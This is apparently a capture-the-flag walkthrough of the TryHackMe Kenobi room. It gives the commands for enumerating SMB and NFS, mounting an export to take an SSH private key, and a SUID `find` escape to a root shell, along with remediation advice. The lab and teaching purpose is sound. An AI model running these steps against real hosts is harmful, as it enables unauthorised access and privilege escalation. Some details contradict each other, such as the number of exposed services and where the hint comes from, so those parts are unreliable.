> [!NOTE]
> **Room notes.** Values obtained in the live room are redacted and command output
> is illustrative. Work the instance to obtain the real values.

## Know — Foundations and terminology

TryHackMe Kenobi is an easy Linux room with several exposed services. The intended path moves through enumeration, a vulnerable file-sharing service, a mounted network share and a local privilege escalation via a SUID binary. The room teaches service selection: decide which exposed service is the intended route instead of attacking the first one you see.

### Key terms

| Term | What it means in plain English |
| --- | --- |
| **ProFTPD** | A common FTP server; older versions have known file-copy or mod_copy issues. |
| **NFS** | Network File System, which exports directories over the network and can be mounted locally. |
| **showmount** | A command that lists NFS exports on a server. |
| **SUID** | A Linux permission bit that runs a program as its file owner. |
| **SMB** | Windows file sharing, often on ports 139 and 445. |
| **Enumeration** | Systematically listing services, shares, versions and permissions. |

### Executive summary

Kenobi exposes three services: SMB, a ProFTPD instance and NFS. The room's lesson
is selection — deciding which service is the intended path, and why the others are
either a distraction or a supporting clue.

The chain is: enumerate SMB for a share, discover a credential hint, mount NFS to
read a private key, then escalate through a misconfigured binary.

### Room information

| Field | Value |
| --- | --- |
| Platform | TryHackMe |
| Room | Kenobi |
| Difficulty | Easy |
| Operating system | Linux |
| Category | Linux, service enumeration |
| Skills | SMB, NFS, SUID analysis, credential reuse |

### Objectives

- Enumerate SMB and NFS and interpret share permissions.
- Use information from one service to unlock another.
- Escalate using a legitimately configured but unsafe binary feature.
- Document the decision points, not just the commands.

### Tools used

| Tool | Purpose |
| --- | --- |
| `nmap` | Service discovery |
| `smbclient`, `smbmap` | SMB enumeration |
| `showmount`, `mount` | NFS inspection |
| `searchsploit` | Version research |
| `gobuster` | Web enumeration |

## Understand — How it works under the hood

Kenobi exposes FTP, SMB, SSH and NFS. The FTP service allows unauthenticated access to a public share containing a hint; another FTP feature lets you copy files into a web-readable directory. NFS exports a home directory; mounting it locally reveals an SSH private key. The key logs you in as a normal user, and a root-owned SUID binary with a known escape then executes commands as root. Each step uses a service that trusted the network too much.

### How it works, step by step

1. **Enumerate.** Scan ports and versions with Nmap, then list SMB shares and NFS exports.
2. **Inspect public shares.** Connect to FTP and NFS anonymously where allowed and read files.
3. **Gain a shell.** Use the discovered credentials or key to SSH in.
4. **Escalate.** Find SUID binaries, identify the escape for the installed version and run it to become root.
5. **Record evidence.** Keep the service versions, share paths, key location and SUID path.

## Practice — Step-by-step walkthrough

> Work only in an authorised lab or within a written scope. Use test accounts and test data, keep the request rate low, and stop once you have enough evidence to prove the point.

### Initial reconnaissance

```bash
nmap -Pn -sV -sC -p- <room-ip> -oN nmap-kenobi.txt
```

Expect:

| Port | Service | Note |
| --- | --- | --- |
| 21 | ProFTPD | Version matters |
| 22 | SSH | Key-based access likely |
| 80 | HTTP | Small site |
| 111/2049 | NFS | Share enumeration |
| 139/445 | SMB | Share enumeration |

Five services is enough to require a plan. Record the versions before choosing.

### Enumeration

#### SMB

```bash
smbclient -L //<room-ip>/ -N
smbmap -H <room-ip>
```

Look for a readable share with an unusual name. Read its contents, including any
files that look like notes or logs. A share often contains the first credential or
the first hint.

```bash
smbclient //<room-ip>/<share> -N
> ls
> get <file>
```

#### NFS

```bash
showmount -e <room-ip>
```

An exported directory with a permissive host range can be mounted locally:

```bash
mkdir -p /tmp/kenobi
sudo mount -t nfs <room-ip>:/export/kenobi /tmp/kenobi
ls -la /tmp/kenobi
```

Read the contents. A private key or an id_rsa here is the pivot.

#### Web

```bash
gobuster dir -u http://<room-ip>/ -w /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt
```

A small site often hides one interesting route. Check the HTML source for
comments and author names.

#### ProFTPD

The version is the clue. Search for it:

```bash
searchsploit proftpd <version>
```

If a public module vulnerability applies, it may allow file copy rather than
execution — which is still useful if the copied file is a key.

### Vulnerability identification

Two findings usually combine:

1. **Information exposure.** SMB or NFS exposes material that should not be
   readable without authentication.
2. **Unsafe feature use.** A local binary is configured to run an external program
   with elevated privileges, so controlling that program controls the privilege.

Neither is an exploit chain on its own; together they produce one.

### Exploitation

1. Use the readable share to discover a username or hint.
2. Mount NFS and read the private key.
3. Use the key for SSH access as the user who owns it.

```bash
chmod 600 kenobi_id_rsa
ssh -i kenobi_id_rsa <user>@<room-ip>
```

If the key is passphrase-protected and the room provides a passphrase hint, apply
it here. Record which service produced which piece of the puzzle.

> [!TIP]
> When several services are exposed, write a one-line hypothesis for each before
> testing. It prevents an hour of wandering between them.

### Privilege escalation

The classic path on this room is a `find` binary with the SUID bit or an equivalent
permission that lets it run commands as root.

Check first:

```bash
id
sudo -l
find / -perm -4000 -type f 2>/dev/null
```

If `find` is SUID:

```bash
find . -exec /bin/sh -p \; -quit
```

Verify the resulting identity:

```bash
id
```

The lesson is not the payload. It is that GTFOBins-style abuse works whenever a
binary with elevated privileges can be made to execute another program. The fix is
to remove the bit and use a capability or a wrapper with a fixed argument list.

### Flags and completion evidence

Flags are redacted. Record:

- Which service exposed each hint.
- Which file provided the key.
- The exact SUID binary and its mode.

## Master — Advanced edge cases, chaining and defense

Experienced testers focus on the decision tree. They compare service versions with public advisories but confirm behaviour before choosing an exploit. For NFS they understand export options such as no_root_squash and how UID mapping works. They search SUID binaries with find / -perm -4000 -type f 2>/dev/null and check GTFOBins for each candidate. They explain fixes: restrict FTP write permissions, avoid exporting sensitive directories, remove unnecessary SUID bits and update software.

### Defense and remediation

- Configure NFS exports with least privilege and never export sensitive home directories broadly.
- Restrict FTP permissions and keep services patched.
- Remove unnecessary SUID bits and monitor for suspicious SUID execution.

### Common beginner mistakes

- Attacking every open port before checking the easiest public shares.
- Mounting NFS as root and changing ownership of files, which can break the path.
- Running random SUID exploits before checking the program version.
- Forgetting to unmount NFS shares when finished.

### Lessons learned

- Multiple services require a prioritisation decision.
- NFS exports are frequently over-permissive.
- A private key is often more valuable than a password hash.
- SUID on an interpreter-capable binary is root.
- Version banners guide research but need confirmation.

### Mitigation and remediation

| Issue | Control |
| --- | --- |
| Anonymous SMB access | Require authentication, restrict shares |
| NFS exported to any host | Restrict by host and use `root_squash` |
| SUID on general-purpose binaries | Remove the bit; use least privilege |
| Weak credential hygiene | Unique credentials per service |

### References

- TryHackMe — Kenobi room.
- GTFOBins — SUID abuse reference.
- NFS documentation for export options.
